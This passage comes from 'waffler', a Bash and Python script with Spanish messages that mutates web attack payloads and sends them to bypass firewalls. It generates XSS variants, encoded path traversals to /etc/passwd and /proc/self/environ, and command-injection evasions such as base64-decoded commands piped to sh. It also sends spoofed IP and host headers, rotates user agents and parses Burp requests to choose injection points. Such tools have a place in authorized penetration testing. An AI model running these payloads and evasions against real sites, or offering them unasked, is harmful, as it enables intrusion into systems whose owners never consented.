add(p.replace('alert(1)','alert`1`'))
add(p.replace('alert','confirm'))
add(p.replace('alert','prompt'))
# javascript: scheme variants
if 'javascript' in p.lower():
    import re
    add(re.sub(r'javascript:', 'java%0ascript:', p, flags=re.I))
    add(re.sub(r'javascript:', 'java%09script:', p, flags=re.I))
    add(re.sub(r'javascript:', 'jAvAsCrIpT:', p, flags=re.I))
# Tag slash variants
add(p.replace('<img','<img/').replace('<svg','<svg/'))
# Full url-encoded
add(urllib.parse.quote(p, safe=''))
# Scriptless/common WAF bypasses
for v in [
    '<a href=javascript:alert(1)>x</a>',
    '<svg><animatetransform onbegin=alert(1)></svg>',
    "'><svg/onload=alert(1)>",
    '"><svg/onload=alert(1)>',
    '</script><svg/onload=alert(1)>',
    '<ScRiPt>alert(1)</ScRiPt>',
    '<img src=x onerror=prompt(1)>',
    '<svg/onload=confirm(1)>',
]: add(v)

for x in out:
    print(x)
PY
}

mutate_lfi() {
  local p="$1"
  local out=()
  out+=("$p")

  # Double encoding
  out+=("$(printf '%s' "$p" | sed 's/\.\./%2e%2e/g; s/\//%2f/g')")
  out+=("$(printf '%s' "$p" | sed 's/\.\./%252e%252e/g; s/\//%252f/g')")

  # Mixed encoding
  out+=("$(printf '%s' "$p" | sed 's/\.\./..%2f/g')")
  out+=("$(printf '%s' "$p" | sed 's/\.\./%2e%2e%2f/g')")
  out+=("$(printf '%s' "$p" | sed 's/\.\./..%c0%af/g')")

  # Backslash (windows / some filters)
  out+=("$(printf '%s' "$p" | sed 's/\//\\\\/g')")

  # Dot truncation / extra dots
  out+=("$(printf '%s' "$p" | sed 's/\.\./....\/\//g')")

  # Null byte (legacy)
  out+=("${p}%00")
  out+=("${p}%00.jpg")

  # Double slash
  out+=("$(printf '%s' "$p" | sed 's/\//\/\//g')")

  # Path normalization tricks
  out+=("$(printf '%s' "$p" | sed 's/\.\.\//....\/\//g')")

  # Wrapper variations
  if printf '%s' "$p" | grep -qi "etc/passwd"; then
    out+=("/etc/passwd")
    out+=("....//....//....//etc/passwd")
    out+=("..%2f..%2f..%2fetc%2fpasswd")
    out+=("%252e%252e%252f%252e%252e%252f%252e%252e%252fetc%252fpasswd")
    out+=("/proc/self/environ")
    out+=("php://filter/convert.base64-encode/resource=/etc/passwd")
    out+=("php://filter/resource=/etc/passwd")
    out+=("file:///etc/passwd")
  fi

  # Full encode
  out+=("$(url_encode "$p")")

  printf '%s\n' "${out[@]}" | awk 'NF && !seen[$0]++'
}

mutate_rce() {
  local p="$1"
  local out=()
  out+=("$p")

  # Space bypass
  out+=("$(printf '%s' "$p" | sed 's/ /${IFS}/g')")
  out+=("$(printf '%s' "$p" | sed 's/ /%09/g')")
  out+=("$(printf '%s' "$p" | sed 's/ /$IFS$9/g')")

  # Command separators
  out+=("$(printf '%s' "$p" | sed 's/;/%0a/g')")
  out+=("$(printf '%s' "$p" | sed 's/&&/%26%26/g; s/|/%7c/g')")

  # Quote/concat tricks
  out+=("$(printf '%s' "$p" | sed -E 's/\bcat\b/c'"'"'a'"'"'t/g; s/\bls\b/l'"'"'s'"'"'/g; s/\bid\b/i'"'"'d'"'"'/g; s/\bwhoami\b/w'"'"'hoami'"'"'/g')")
  out+=("$(printf '%s' "$p" | sed -E 's/\bcat\b/c\\at/g; s/\bls\b/l\\s/g; s/\bid\b/i\\d/g')")

  # Wildcards
  out+=("$(printf '%s' "$p" | sed -E 's/\bcat\b/c?t/g; s/\bls\b/l?s/g; s/\bwhoami\b/who?mi/g')")

  # Variable expansion
  out+=("$(printf '%s' "$p" | sed -E 's/\bcat\b/c${u}at/g; s/\bwhoami\b/w${u}hoami/g')")

  # Base64 (common) - for simple `id`/`whoami` payloads
  if printf '%s' "$p" | grep -Eq '\b(id|whoami|ls)\b'; then
    local cmd
    cmd=$(printf '%s' "$p" | grep -oE '(id|whoami|ls[^;&|`]*)' | head -n1)
    if [[ -n "$cmd" ]]; then
      local b64
      b64=$(printf '%s' "$cmd" | base64 | tr -d '\n')
      out+=(";\`echo ${b64}|base64 -d|sh\`")
      out+=("|echo ${b64}|base64 -d|sh")
    fi
  fi

  # URL encode
  out+=("$(url_encode "$p")")

  printf '%s\n' "${out[@]}" | awk 'NF && !seen[$0]++'
}

mutate_ssti() {
  local p="$1"
  local out=()
  out+=("$p")

  # Basic template variations
  out+=("$(printf '%s' "$p" | sed 's/{{/${{/g; s/}}/}}/g')") # no-op keep
  out+=("$(printf '%s' "$p" | sed 's/{{/[% raw %]{{[% endraw %]/g' 2>/dev/null || true)")

  # Common probes
  out+=("{{7*7}}")
  out+=("\${7*7}")
  out+=("<%= 7*7 %>")
  out+=("#{7*7}")
  out+=("{{7*'7'}}")
  out+=("\${{7*7}}")

  # Spacing / obfuscation
  out+=("$(printf '%s' "$p" | sed 's/{{/{{ /g; s/}}/ }}/g')")
  out+=("$(printf '%s' "$p" | sed 's/{/%7b/g; s/}/%7d/g')")
  out+=("$(printf '%s' "$p" | sed 's/{/%257b/g; s/}/%257d/g')")

  # Alternative delimiters
  out+=("$(printf '%s' "$p" | sed 's/{{/\[\[/g; s/}}/\]\]/g')")

  out+=("$(url_encode "$p")")
  printf '%s\n' "${out[@]}" | awk 'NF && !seen[$0]++'
}

mutate_generic() {
  local p="$1"
  local out=()
  out+=("$p")
  out+=("$(url_encode "$p")")
  out+=("$(printf '%s' "$p" | sed 's/ /%20/g')")
  out+=("$(printf '%s' "$p" | sed 's/ /+/g')")
  out+=("$(printf '%s' "$p" | sed 's/ /%09/g')")
  printf '%s\n' "${out[@]}" | awk 'NF && !seen[$0]++'
}

generate_mutations() {
  local payload="$1" type="$2"
  case "$type" in
    sqli)         mutate_sqli "$payload" ;;
    xss)          mutate_xss "$payload" ;;
    lfi)          mutate_lfi "$payload" ;;
    rce)          mutate_rce "$payload" ;;
    ssti)         mutate_ssti "$payload" ;;
    nosqli)       mutate_nosqli "$payload" ;;
    ssrf)         mutate_ssrf "$payload" ;;
    xxe)          mutate_xxe "$payload" ;;
    crlf)         mutate_crlf "$payload" ;;
    openredirect) mutate_generic "$payload" ;;
    generic)      mutate_generic "$payload" ;;
    *)            mutate_generic "$payload" ;;
  esac
}

# Expand seed payloads of a type through its mutator (bounded)
expand_type() {
  local type="$1" limit="${2:-60}"
  local n=0
  while IFS= read -r seed; do
    [[ -z "$seed" ]] && continue
    # emit the seed itself, then its mutations
    printf '%s\n' "$seed"
    while IFS= read -r mut; do
      [[ -z "$mut" ]] && continue
      printf '%s\n' "$mut"
      n=$((n+1))
      [[ $n -ge $limit ]] && break 2
    done < <(generate_mutations "$seed" "$type")
  done < <(seed_payloads "$type")
}

# -------------------------
# HTTP
# -------------------------
normalize_url_for_request() {
  python3 - "$1" <<'PY'
import sys, urllib.parse
url = sys.argv[1]
p = urllib.parse.urlsplit(url)
pairs = urllib.parse.parse_qsl(p.query, keep_blank_values=True)
out = []
for k, v in pairs:
    out.append(urllib.parse.quote(k, safe='') + '=' + urllib.parse.quote(v, safe=''))
query = '&'.join(out)
print(urllib.parse.urlunsplit((p.scheme, p.netloc, p.path or '/', query, '')))
PY
}

# Extra anti-WAF headers (populated when -e headers)
EXTRA_HEADERS=()
USE_CHUNKED=0
UA_ROTATION=0

USER_AGENTS=(
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36"
  "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36"
  "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36"
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:126.0) Gecko/20100101 Firefox/126.0"
  "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Safari/605.1.15"
  "Mozilla/5.0 (Linux; Android 13; SM-G991B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Mobile Safari/537.36"
  "Mozilla/5.0 (iPhone; CPU iPhone OS 17_4 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Mobile/15E148 Safari/604.1"
)

build_antiwaf_headers() {
  EXTRA_HEADERS=(
    "X-Forwarded-For: 127.0.0.1"
    "X-Real-IP: 127.0.0.1"
    "X-Originating-IP: 127.0.0.1"
    "X-Remote-IP: 127.0.0.1"
    "X-Client-IP: 127.0.0.1"
    "X-Forwarded-Host: localhost"
    "X-Host: localhost"
    "X-Original-URL: /"
    "X-Rewrite-URL: /"
    "X-Custom-IP-Authorization: 127.0.0.1"
    "Forwarded: for=127.0.0.1;proto=http;host=localhost"
    "X-Forwarded-Proto: http"
    "Referer: https://www.google.com/"
    "Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8"
    "Accept-Language: en-US,en;q=0.9"
    "Accept-Encoding: gzip, deflate, br"
    "Cache-Control: max-age=0"
    "Sec-Fetch-Dest: document"
    "Sec-Fetch-Mode: navigate"
    "Sec-Fetch-Site: none"
    "Sec-Fetch-User: ?1"
    "Sec-Ch-Ua: \"Chromium\";v=\"124\", \"Google Chrome\";v=\"124\", \"Not-A.Brand\";v=\"99\""
    "Sec-Ch-Ua-Mobile: ?0"
    "Sec-Ch-Ua-Platform: \"Windows\""
    "DNT: 1"
    "Upgrade-Insecure-Requests: 1"
  )
}

rotate_user_agent() {
  local idx=$((RANDOM % ${#USER_AGENTS[@]}))
  USER_AGENT="${USER_AGENTS[$idx]}"
}

evasion_enabled() {
  # $1 = mode name; returns 0 if EVASION list contains it
  case ",$EVASION," in
    *",$1,"*) return 0 ;;
    *) return 1 ;;
  esac
}

do_request() {
  # $1=url  $2=output_body_file  [$3=body_data]
  local req_url="$1" out_file="$2" body_data="${3:-}"
  local -a cmd=(curl -sS -o "$out_file" -w '%{http_code}__SIZE__%{size_download}__TIME__%{time_total}' -m "$TIMEOUT" -A "$USER_AGENT" -X "$HTTP_METHOD")
  if [[ $INSECURE -eq 1 ]]; then cmd+=(-k); fi
  if [[ $FOLLOW_REDIRECTS -eq 1 ]]; then cmd+=(-L); fi
  if [[ -n "$PROXY" ]]; then cmd+=(--proxy "$PROXY"); fi
  if [[ -n "$COOKIES" ]]; then cmd+=(-H "Cookie: $COOKIES"); fi
  if [[ $USE_CHUNKED -eq 1 ]]; then cmd+=(-H "Transfer-Encoding: chunked"); fi
  if evasion_enabled "headers"; then
    for h in "${EXTRA_HEADERS[@]}"; do cmd+=(-H "$h"); done
  fi
  for h in "${CUSTOM_HEADERS[@]}"; do
    cmd+=(-H "$h")
  done
  if [[ -n "$body_data" ]]; then
    cmd+=(--data-raw "$body_data")
  fi
  cmd+=("$req_url")
  "${cmd[@]}" 2>/dev/null || true
}

parse_request_file() {
  # Reads request file (any extension). Supports:
  # - Burp Suite raw request
  # - curl command
  # - httpie command
  # - HTTP/1.1 raw request
  # - Proxy logs (simplified)
  # Outputs tab-separated key=value pairs for parsing
  local req_file="$1"
  python3 - "$req_file" "$URL" "$PARAM" "$ONLY_TYPES" "$SKIP_TYPES" "$AUTO_MODE" <<'PY'
import sys, urllib.parse, json, re, os, shlex

req_path = sys.argv[1]
given_url = sys.argv[2]
forced_param = sys.argv[3]
only_types = sys.argv[4]
skip_types = sys.argv[5]
auto_mode = sys.argv[6] == '1'

with open(req_path, 'rb') as f:
    raw = f.read().replace(b'\r\n', b'\n').replace(b'\r', b'\n')
text = raw.decode('utf-8', errors='replace').strip()

# Detect format
is_raw = False
is_curl = False
is_httpie = False
lines = text.split('\n')

# Check for HTTP/1.1 request line (Burp raw)
if lines and re.search(r'^[A-Z]+\s+\S+\s+HTTP/\d\.\d', lines[0]):
    is_raw = True
elif lines and text.startswith('curl '):
    is_curl = True
elif lines and re.match(r'^[A-Z]+\s+\S+\s*$', lines[0]):
    is_raw = True
elif lines and any(line.startswith('http ') for line in lines):
    is_httpie = True
else:
    is_raw = True

method = 'GET'
url = given_url or ''
host = ''
headers = {}
header_order = []
cookie = ''
body_text = ''
content_type = ''

def unquote(s):
    s = s.strip()
    if s.startswith("'") and s.endswith("'"):
        return s[1:-1]
    if s.startswith('"') and s.endswith('"'):
        return s[1:-1]
    return s

if is_curl:
    url_match = re.search(r'curl\s+(?:[\'"]?)(https?://[^\s\'"\\]+)', text)
    if url_match:
        url = url_match.group(1)
    if '-X' in text or '--request' in text:
        m = re.search(r'-(?:X|-request)\s+(\w+)', text)
        if m: method = m.group(1).upper()
    elif '-d' in text or '--data' in text or '--data-binary' in text:
        method = 'POST'
    for m in re.finditer(r'-H\s+([\'"]?)([^\'"\s]+)\1:\s*([^\s\'"]+)', text):
        k, v = m.group(2), m.group(3)
        headers[k.lower()] = v
        header_order.append((k, v))
    data_match = re.search(r'--data(?:-binary)?\s+(?:[\'"]?)([^\s\'"]+)', text)
    if data_match:
        body_file = data_match.group(1)
        if body_file.startswith('@'):
            pass
        else:
            body_text = unquote(body_file)
    if 'cookie' in headers:
        cookie = headers['cookie']
    if url:
        p = urllib.parse.urlsplit(url)
        host = p.netloc
        content_type = headers.get('content-type', '')

elif is_httpie:
    parts = shlex.split(text)
    if parts and parts[0] in ('http', 'https'):
        scheme = parts[0]
        method = 'GET'
        idx = 1
        if idx < len(parts) and parts[idx].upper() in ('GET','POST','PUT','DELETE','PATCH','HEAD','OPTIONS'):
            method = parts[idx].upper()
            idx += 1
        if idx < len(parts):
            url = f"{scheme}://{parts[idx]}"
            idx += 1
        body_parts = []
        while idx < len(parts):
            if '=' in parts[idx] and not parts[idx].startswith('-'):
                body_parts.append(parts[idx])
                idx += 1
        if body_parts:
            body_text = '&'.join(body_parts)
            content_type = 'application/x-www-form-urlencoded'
        p = urllib.parse.urlsplit(url)
        host = p.netloc
        headers['user-agent'] = 'HTTPie/3.2.1'
        header_order.append(('User-Agent', 'HTTPie/3.2.1'))

elif is_raw:
    if b'\n\n' in raw:
        head, body_bytes = raw.split(b'\n\n', 1)
        body_text = body_bytes.decode('utf-8', errors='replace')
    else:
        head = raw
    head_lines = head.decode('utf-8', errors='replace').split('\n')
    if not head_lines:
        print('ERROR\tEmpty request')
        sys.exit(0)
    req_line = head_lines[0].strip()
    
    # Parse headers FIRST (needed for host)
    for line in head_lines[1:]:
        if not line.strip():
            continue
        if ':' in line:
            k, v = line.split(':', 1)
            k = k.strip()
            v = v.strip()
            headers[k.lower()] = v
            header_order.append((k, v))
    
    host = headers.get('host', '')
    
    m = re.match(r'^([A-Z]+)\s+(\S+)\s+HTTP/\d\.\d', req_line)
    if not m:
        m2 = re.match(r'^([A-Z]+)\s+(\S+)$', req_line)
        if m2:
            method, target = m2.group(1), m2.group(2)
        else:
            url_match = re.search(r'https?://[^\s]+', text)
            if url_match:
                url = url_match.group(0)
                p = urllib.parse.urlsplit(url)
                method = 'GET'
                host = p.netloc
            else:
                print('ERROR\tNo se pudo parsear la request line: ' + req_line[:120])
                sys.exit(0)
    else:
        method, target = m.group(1), m.group(2)
        if target.startswith('http://') or target.startswith('https://'):
            url = target
            p = urllib.parse.urlsplit(url)
            scheme, host, path, query = p.scheme, p.netloc, p.path or '/', p.query
        else:
            if not host:
                print('ERROR\tFalta header Host en la request')
                sys.exit(0)
            scheme = 'https' if headers.get('x-forwarded-proto','').lower() == 'https' else 'http'
            url = f"{scheme}://{host}{target}"
            p = urllib.parse.urlsplit(url)
            path, query = p.path or '/', p.query

    if 'cookie' in headers:
        cookie = headers['cookie']
    content_type = headers.get('content-type', '')

body_params = []
body_kind = 'none'
if body_text.strip():
    ct = content_type.lower()
    if 'application/json' in ct:
        body_kind = 'json'
        try:
            obj = json.loads(body_text)
            if isinstance(obj, dict):
                for k,v in obj.items():
                    body_params.append((k, '' if v is None else str(v)))
        except Exception:
            pass
    elif 'application/x-www-form-urlencoded' in ct or ('=' in body_text and not body_text.lstrip().startswith('{')):
        body_kind = 'form'
        body_params = urllib.parse.parse_qsl(body_text, keep_blank_values=True)
    else:
        if '=' in body_text and '&' in body_text:
            body_kind = 'form'
            body_params = urllib.parse.parse_qsl(body_text, keep_blank_values=True)
        else:
            body_kind = 'raw'

query_params = []
if url:
    p = urllib.parse.urlsplit(url)
    query_params = urllib.parse.parse_qsl(p.query, keep_blank_values=True)

def param_score(name, value):
    s = 0
    vl = (value or '').lower()
    name_lc = name.lower()
    if re.search(r"(union\s+select|select.+from|or\s+1=1|and\s+1=1|--|#|/\*|information_schema|sleep\(|benchmark\(|waitfor)", vl):
        s += 50
    if re.search(r"([$]ne|[$]gt|[$]lt|[$]where|\{[$]ne|[$]regex|true,|false,)", vl):
        s += 40
    if re.search(r"(<script|javascript:|onerror=|onload=|alert\(|<svg|<img)", vl):
        s += 35
    if re.search(r"(\.\./|\.\.\\\\|/etc/passwd|php://|file://|expect://)", vl):
        s += 30
    if re.search(r"(;.*cat|;.*ls|;.*id|;.*whoami|\||[$]\(|\|)", vl):
        s += 25
    if re.search(r"(\{\{.*\}\}|[$]\{.*\}|<%.*%>|#\{.*\})", value or ''):
        s += 30
    if re.search(r"(gopher://|dict://|169\.254\.169\.254|127\.0\.0\.1|localhost|metadata\.google)", vl):
        s += 25
    if re.search(r"(<!doctype|<!entity|system\s+\"(file|php)|parameter\s+entity)", vl):
        s += 25
    if re.search(r"(%0d|%0a|%250d|%250a|set-cookie:|location:)", vl):
        s += 20
    if name_lc in ('id','q','search','query','name','user','username','email','login'):
        s += 5
    if name_lc in ('file','path','url','redirect','next','return','dest','callback','redir','goto'):
        s += 8
    if name_lc in ('cmd','command','exec','run','eval','code'):
        s += 10
    if len(vl) < 3:
        s -= 5
    return s

all_params = []
for k,v in query_params:
    all_params.append(('query', k, v, param_score(k,v)))
for k,v in body_params:
    all_params.append(('body', k, v, param_score(k,v)))

chosen = None
best_score = -999
for loc,k,v,score in all_params:
    if score > best_score:
        best_score = score
        chosen = (loc,k,v,score)

if forced_param:
    for loc,k,v,score in all_params:
        if k == forced_param:
            chosen = (loc,k,v,score)
            break

attack_types = []
if chosen:
    loc,k,v,score = chosen
    vl = v.lower()
    if re.search(r"(union\s+select|select.+from|or\s+1=1|and\s+1=1|--|#|/\*|information_schema|sleep\(|benchmark\(|waitfor)", vl):
        attack_types.append('sqli')
    elif re.search(r"('|\"|%27|%22).*(or|and).*(=|like)", vl):
        attack_types.append('sqli')
    if re.search(r"([$]ne|[$]gt|[$]lt|[$]where|\{[$]ne|[$]regex|true,|false,)", vl):
        attack_types.append('nosqli')
    if re.search(r"(<script|javascript:|onerror=|onload=|alert\(|<svg|<img)", vl):
        attack_types.append('xss')
    if re.search(r"(\.\./|\.\.\\\\|/etc/passwd|php://|file://|expect://)", vl):
        attack_types.append('lfi')
    if re.search(r"(;.*cat|;.*ls|;.*id|;.*whoami|\||[$]\(|\|)", vl):
        attack_types.append('rce')
    if re.search(r"(\{\{.*\}\}|[$]\{.*\}|<%.*%>|#\{.*\})", v):
        attack_types.append('ssti')
    if re.search(r"(gopher://|dict://|169\.254\.169\.254|127\.0\.0\.1|localhost|metadata\.google)", vl):
        attack_types.append('ssrf')
    if re.search(r"(<!doctype|<!entity|system\s+\"(file|php)|parameter\s+entity)", vl):
        attack_types.append('xxe')
    if re.search(r"(%0d|%0a|%250d|%250a|set-cookie:|location:)", vl):
        attack_types.append('crlf')
    if re.search(r"(https?://|//[a-z0-9]|%2f%2f|@)", vl) and re.search(r"(redirect|url|next|return|dest|continue|go|r=|u=)", vl):
        attack_types.append('openredirect')
    if not attack_types:
        if k.lower() in ('file','path'):
            attack_types.append('lfi')
        elif k.lower() in ('url','redirect','next','return','dest'):
            attack_types.append('ssrf')
            attack_types.append('openredirect')
        elif k.lower() in ('cmd','command','exec','eval','code'):
            attack_types.append('rce')
        elif k.lower() in ('q','search','query'):
            attack_types.append('xss')
            attack_types.append('sqli')
        else:
            attack_types.append('generic')

# Auto mode: if no clear payload detected, test all relevant types
if not attack_types or attack_types == ['generic']:
    attack_types = ['sqli','xss','ssti','lfi','ssrf','rce','nosqli','xxe','crlf','openredirect']
elif auto_mode:
    # In auto mode, also add related types
    type_map = {
        'sqli': ['nosqli','ssti'],
        'xss': ['ssti'],
        'lfi': ['ssrf','xxe'],
        'ssrf': ['xxe','openredirect'],
        'rce': ['ssti'],
        'nosqli': ['sqli'],
    }
    for t in list(attack_types):
        for related in type_map.get(t, []):
            if related not in attack_types:
                attack_types.append(related)

if only_types:
    only_set = set(t.strip() for t in only_types.split(','))
    attack_types = [t for t in attack_types if t in only_set]
if skip_types:
    skip_set = set(t.strip() for t in skip_types.split(','))
    attack_types = [t for t in attack_types if t not in skip_set]
if not attack_types:
    attack_types = ['generic']

body_template = ''
if body_kind == 'form' and chosen and chosen[0] == 'body':
    parts = []
    found = False
    for k,v in body_params:
        if k == chosen[1] and not found:
            parts.append(urllib.parse.quote(k, safe='') + '={{payload}}')
            found = True
        else:
            parts.append(urllib.parse.quote(k, safe='') + '=' + urllib.parse.quote(v, safe=''))
    body_template = '&'.join(parts)
elif body_kind == 'json' and chosen and chosen[0] == 'body':
    try:
        obj = json.loads(body_text)
        if isinstance(obj, dict):
            obj2 = dict(obj)
            obj2[chosen[1]] = '__WAFFLER_PAYLOAD__'
            body_template = json.dumps(obj2, ensure_ascii=False).replace('__WAFFLER_PAYLOAD__', '{{payload}}')
    except Exception:
        body_template = body_text
elif body_text.strip():
    body_template = body_text.replace('\n', '\\n')

print('METHOD\t' + method)
print('URL\t' + url)
print('COOKIE\t' + cookie)
skip = {'host','content-length','cookie'}
for k,v in header_order:
    if k.lower() in skip:
        continue
    print('HEADER\t' + k + ': ' + v)
print('BODY\t' + body_template)
print('BODY_KIND\t' + body_kind)
if chosen:
    print('TARGET_PARAM\t' + chosen[1])
    print('TARGET_VALUE\t' + chosen[2])
    print('TARGET_LOC\t' + chosen[0])
    print('TARGET_SCORE\t' + str(chosen[3]))
else:
    print('TARGET_PARAM\t')
    print('TARGET_VALUE\t')
    print('TARGET_LOC\t')
    print('TARGET_SCORE\t')
print('ATTACK_TYPES\t' + ','.join(attack_types))
print('END\t1')
PY
}

# -------------------------
# Main
# -------------------------
banner

# Parse raw Burp request if provided
if [[ -n "$RAW_REQUEST" ]]; then
  log "Parseando request raw (Burp)..."
  REQ_TMP="/tmp/opencode"
  mkdir -p "$REQ_TMP" 2>/dev/null || REQ_TMP="${TMPDIR:-/tmp}"
  REQ_PARSE_FILE=$(mktemp "$REQ_TMP/waffler_req.XXXXXX")
  printf '%s' "$RAW_REQUEST" > "$REQ_PARSE_FILE"
  PARSED=$(parse_request_file "$REQ_PARSE_FILE")
  rm -f "$REQ_PARSE_FILE"

  P_METHOD=""; P_URL=""; P_COOKIE=""; P_BODY=""; P_BODY_KIND=""; P_TARGET_PARAM=""; P_TARGET_VALUE=""; P_TARGET_LOC=""; P_TARGET_SCORE=""; P_ATTACK_TYPES=""
  while IFS=$'\t' read -r key value; do
    case "$key" in
      METHOD) P_METHOD="$value" ;;
      URL) [[ -z "$URL" ]] && P_URL="$value" || P_URL="$URL" ;;
      COOKIE) P_COOKIE="$value" ;;
      HEADER) CUSTOM_HEADERS+=("$value") ;;
      BODY) P_BODY=$(printf '%b' "$value") ;;
      BODY_KIND) P_BODY_KIND="$value" ;;
      TARGET_PARAM) P_TARGET_PARAM="$value" ;;
      TARGET_VALUE) P_TARGET_VALUE="$value" ;;
      TARGET_LOC) P_TARGET_LOC="$value" ;;
      TARGET_SCORE) P_TARGET_SCORE="$value" ;;
      ATTACK_TYPES) P_ATTACK_TYPES="$value" ;;
      ERROR) die "$value" ;;
    esac
  done <<< "$PARSED"

  [[ -n "$P_URL" ]] && URL="$P_URL"
  [[ -n "$P_METHOD" ]] && HTTP_METHOD="$P_METHOD"
  if [[ -n "$P_COOKIE" && -z "$COOKIES" ]]; then COOKIES="$P_COOKIE"; fi
  if [[ -n "$P_BODY" && -z "$BODY_TEMPLATE" ]]; then BODY_TEMPLATE="$P_BODY"; fi
  if [[ -n "$P_TARGET_PARAM" && -z "$PARAM" ]]; then
    if [[ "$P_TARGET_LOC" == "body" ]]; then
      FORCE_BODY_TARGET=1
      BODY_TARGET_PARAM="$P_TARGET_PARAM"
      BODY_TARGET_VALUE="$P_TARGET_VALUE"
    else
      PARAM="$P_TARGET_PARAM"
    fi
  fi

  info "Request parseada: $HTTP_METHOD $URL"
  [[ -n "$P_TARGET_PARAM" ]] && info "Parámetro detectado: $P_TARGET_PARAM (score: ${P_TARGET_SCORE:-N/A})"
  [[ -n "$P_ATTACK_TYPES" ]] && info "Tipos de ataque detectados: $P_ATTACK_TYPES"
  [[ -n "$P_ATTACK_TYPES" && -z "$ONLY_TYPES" ]] && ONLY_TYPES="$P_ATTACK_TYPES"
  [[ -n "$P_BODY_KIND" && "$P_BODY_KIND" != "none" ]] && info "Body: $P_BODY_KIND"
  echo
fi

# Basic URL validation
if [[ ! "$URL" =~ ^https?:// ]]; then
  die "La URL debe empezar por http:// o https://"
fi

SCHEME=$(parse_url_component "$URL" "scheme")
HOST=$(parse_url_component "$URL" "host")
PATH_PART=$(parse_url_component "$URL" "path")
QUERY=$(parse_url_component "$URL" "query")
BASE=$(parse_url_component "$URL" "base")

if [[ -z "$QUERY" && ( -z "$BODY_TEMPLATE" || "$BODY_TEMPLATE" != *"{{payload}}"* ) ]]; then
  die "La URL no tiene parámetros y no se dio -d con {{payload}}. Ej: https://target.com/page?id=1' OR 1=1--"
fi

# Evasion setup
if evasion_enabled "headers"; then build_antiwaf_headers; fi
if evasion_enabled "chunked"; then USE_CHUNKED=1; fi
[[ $DELAY_MS =~ ^[0-9]+$ ]] || DELAY_MS=0
DELAY_SEC=$(LC_ALL=C awk -v ms="$DELAY_MS" 'BEGIN{printf "%.3f", ms/1000}')

# Extract params
mapfile -t PARAM_LINES < <(extract_params "$URL")

# Build list of params to fuzz: "name<TAB>value"
declare -a TEST_PARAMS=()
if [[ ${FORCE_BODY_TARGET:-0} -eq 1 && -n "$BODY_TEMPLATE" ]]; then
  TEST_PARAMS=("__body__"$'	'"${BODY_TARGET_VALUE:-}")
  PARAM="${BODY_TARGET_PARAM:-body}"
elif [[ -n "$PARAM" ]]; then
  for line in "${PARAM_LINES[@]}"; do
    name="${line%%$'\t'*}"
    value="${line#*$'\t'}"
    if [[ "$name" == "$PARAM" ]]; then
      TEST_PARAMS+=("$name"$'\t'"$value")
      break
    fi
  done
  if [[ ${#TEST_PARAMS[@]} -eq 0 ]]; then
    die "El parámetro '$PARAM' no existe en la URL. Parámetros encontrados: $(printf '%s' "${PARAM_LINES[*]}" | sed 's/\t/=.../g')"
  fi
elif [[ $ALL_PARAMS -eq 1 && ${#PARAM_LINES[@]} -gt 0 ]]; then
  TEST_PARAMS=("${PARAM_LINES[@]}")
else
  # Heuristic: pick the param whose value contains "suspicious" chars, else last param
  best_idx=-1
  idx=0
  for line in "${PARAM_LINES[@]}"; do
    name="${line%%$'\t'*}"
    value="${line#*$'\t'}"
    if printf '%s' "$value" | grep -Eq "('|\"|<|>|\.{2}/|union|select|script|alert|onerror|sleep|--|;|\\|\\$\\{|%27|%3c|%3e)"; then
      best_idx=$idx
    fi
    idx=$((idx+1))
  done
  if [[ ${#PARAM_LINES[@]} -gt 0 ]]; then
    if [[ $best_idx -lt 0 ]]; then
      best_idx=$(( ${#PARAM_LINES[@]} - 1 ))
    fi
    chosen="${PARAM_LINES[$best_idx]}"
    TEST_PARAMS=("$chosen")
  fi
fi

if [[ ${#TEST_PARAMS[@]} -eq 0 && -n "$BODY_TEMPLATE" ]]; then
  # fuzz the body token only
  TEST_PARAMS=("__body__"$'\t'"{{payload}}")
fi

TMPDIR=$(mktemp -d /tmp/opencode/waffler.XXXXXX 2>/dev/null || mktemp -d "${TMPDIR:-/tmp}/waffler.XXXXXX")
cleanup() { rm -rf "$TMPDIR"; }
trap cleanup EXIT

# -------------------------
# Global baselines (original URL as-is)
# -------------------------
log "Target: ${BOLD}${SCHEME}://${HOST}${PATH_PART}${RESET}"
echo -e "  ${DIM}Método: $HTTP_METHOD | Evasión: $EVASION | Delay: ${DELAY_MS}ms | Params a fuzzear: ${#TEST_PARAMS[@]}${RESET}"
if [[ -n "$BODY_TEMPLATE" ]]; then
  echo -e "  ${DIM}Body template: ${BODY_TEMPLATE:0:120}${RESET}"
fi
echo

NORMALIZED_URL=$(normalize_url_for_request "$URL")
BODY_FILE="$TMPDIR/baseline_attack.body"
if [[ -n "$BODY_TEMPLATE" && -n "${P_BODY_ORIGINAL:-}" ]]; then
  BASELINE_META=$(do_request "$NORMALIZED_URL" "$BODY_FILE" "$P_BODY_ORIGINAL")
elif [[ -n "$BODY_TEMPLATE" ]]; then
  # fallback: use template with original target value if we have it
  _orig="${BODY_TARGET_VALUE:-${ORIGINAL_VALUE:-test}}"
  BASELINE_META=$(do_request "$NORMALIZED_URL" "$BODY_FILE" "$(build_body "$_orig")")
else
  BASELINE_META=$(do_request "$NORMALIZED_URL" "$BODY_FILE")
fi
BASELINE_CODE="${BASELINE_META%%__SIZE__*}"
rest="${BASELINE_META#*__SIZE__}"
BASELINE_SIZE="${rest%%__TIME__*}"
BASELINE_TIME="${rest#*__TIME__}"
[[ -z "$BASELINE_CODE" ]] && BASELINE_CODE="000"
[[ -z "$BASELINE_SIZE" ]] && BASELINE_SIZE=0
[[ -z "$BASELINE_TIME" ]] && BASELINE_TIME=0

BASELINE_BLOCKED=0
if is_blocked "$BASELINE_CODE" "$BODY_FILE" "$BASELINE_SIZE" "$BASELINE_SIZE"; then
  BASELINE_BLOCKED=1
